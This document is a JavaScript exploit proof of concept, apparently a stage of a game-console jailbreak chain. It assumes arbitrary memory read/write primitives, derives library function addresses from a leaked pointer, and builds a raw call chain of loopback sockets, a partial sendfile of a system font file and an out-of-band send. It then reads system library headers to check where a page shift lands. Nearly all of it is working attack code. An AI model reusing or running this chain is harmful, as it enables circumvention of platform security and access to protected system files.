// Where does a partial sendfile (N=0x12ffe) shift land?
// Read pages 0x0, 0x2000, 0x3000, 0x12000 before/after, then ID Agc/citroncore.
const SF_N = 0x12ffe;

function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };
  const offs = [0x2000, 0x3000, 0x12000];
  const b = offs.map(() => malloc(0x1000));
  const a = offs.map(() => malloc(0x1000));
  const drain = malloc(0x4000);
  const hdrAgc = malloc(0x40), hdrCit = malloc(0x40);
  const saBind = malloc(16);
  write8(saBind + 0, 16); write8(saBind + 1, 2); write8(saBind + 2, 0); write8(saBind + 3, 0);
  write32(saBind + 4, 0x0100007f);
  const saOut = malloc(16); for (let i = 0; i < 16; i++) write8(saOut + i, 0);
  const salen = malloc(4); write32(salen, 16);
  const oob = malloc(1); write8(oob, 0x41);
  const sbytes = malloc(8); write32(sbytes, 0); write32(sbytes + 4, 0);
  const sndbuf = malloc(4); write32(sndbuf, SF_N + 0x10000);
  const rcvbuf = malloc(4); write32(rcvbuf, 0x10000);

  const socket = S(0x1bb10), bind = S(0x1d210), listen = S(0x1b710), getsockname = S(0x1d3f0);
  const connect = S(0x1cbe0), accept = S(0x1b430), close = S(0x1c500);
  const setsockopt = S(0x1c420), open = S(0x1bed0), read = S(0x1b8d0), lseek = S(0x1cf50);
  const sendto = S(0x1d970), sendfile = S(0x1da50), recvfrom = S(0x1cd70);

  const outs = [];
  for (let i = 0; i < offs.length; i++) {
    outs.push({ tag: 'b' + i + 's', addr: b[i], length: 64 });
    outs.push({ tag: 'b' + i + 'e', addr: b[i] + 0xfc0, length: 64 });
    outs.push({ tag: 'a' + i + 's', addr: a[i], length: 64 });
    outs.push({ tag: 'a' + i + 'e', addr: a[i] + 0xfc0, length: 64 });
  }
  outs.push({ tag: 'hdrAgc', addr: hdrAgc, length: 64 }, { tag: 'hdrCit', addr: hdrCit, length: 64 });
  outs.push({ tag: 'sbytes', addr: sbytes, length: 8 });
  globalThis.PROBE_OUTPUTS = outs;

  const calls = [
    { address: socket, args: [2, 1, 0], tag: 'socket_srv' },
    { address: bind, args: [5, saBind, 16], tag: 'bind0' },
    { address: listen, args: [5, 1], tag: 'listen' },
    { address: getsockname, args: [5, saOut, salen], tag: 'getsockname' },
    { address: socket, args: [2, 1, 0], tag: 'socket_cli' },
    { address: connect, args: [8, saOut, 16], tag: 'connect' },
    { address: accept, args: [5, 0, 0], tag: 'accept' },
    { address: open, args: [str('/RY4BD8rpuW/common/font/SST-Roman.otf'), 0, 0], tag: 'f_font' },
    { address: setsockopt, args: [8, 0xffff, 0x1001, sndbuf, 4], tag: 'sndbuf' },
    { address: setsockopt, args: [9, 0xffff, 0x1002, rcvbuf, 4], tag: 'rcvbuf' },
  ];
  for (let i = 0; i < offs.length; i++) {
    calls.push({ address: lseek, args: [10, offs[i], 0], tag: 'lb' + i });
    calls.push({ address: read, args: [10, b[i], 0x1000], tag: 'rb' + i });
  }
  calls.push(
    { address: sendfile, args: [10, 8, 0, SF_N, 0, sbytes], stack_args: [0], tag: 'sendfile' },
    { address: sendto, args: [8, oob, 1, 1, 0, 0], tag: 'send_oob' },
    { address: close, args: [8], tag: 'close_cli' },
  );
  for (let i = 0; i < 6; i++)
    calls.push({ address: recvfrom, args: [9, drain, 0x4000, 0, 0, 0], tag: 'drain' + i });
  for (let i = 0; i < offs.length; i++) {
    calls.push({ address: lseek, args: [10, offs[i], 0], tag: 'la' + i });
    calls.push({ address: read, args: [10, a[i], 0x1000], tag: 'ra' + i });
  }
  // fd 8 was freed by close_cli; Agc lands on 8, citroncore on 11.
  calls.push(
    { address: open, args: [str('/RY4BD8rpuW/common/lib/libSceAgc.sprx'), 0, 0], tag: 'o_agc' },
    { address: lseek, args: [8, 0, 2], tag: 'agc_size' },
    { address: lseek, args: [8, 0, 0], tag: 'agc_seek' },
    { address: read, args: [8, hdrAgc, 0x40], tag: 'agc_hdr' },
    { address: open, args: [str('/RY4BD8rpuW/common/lib/citroncore.elf'), 0, 0], tag: 'o_cit' },
    { address: lseek, args: [11, 0, 2], tag: 'cit_size' },
    { address: lseek, args: [11, 0, 0], tag: 'cit_seek' },
    { address: read, args: [11, hdrCit, 0x40], tag: 'cit_hdr' },
  );
  return calls;
}
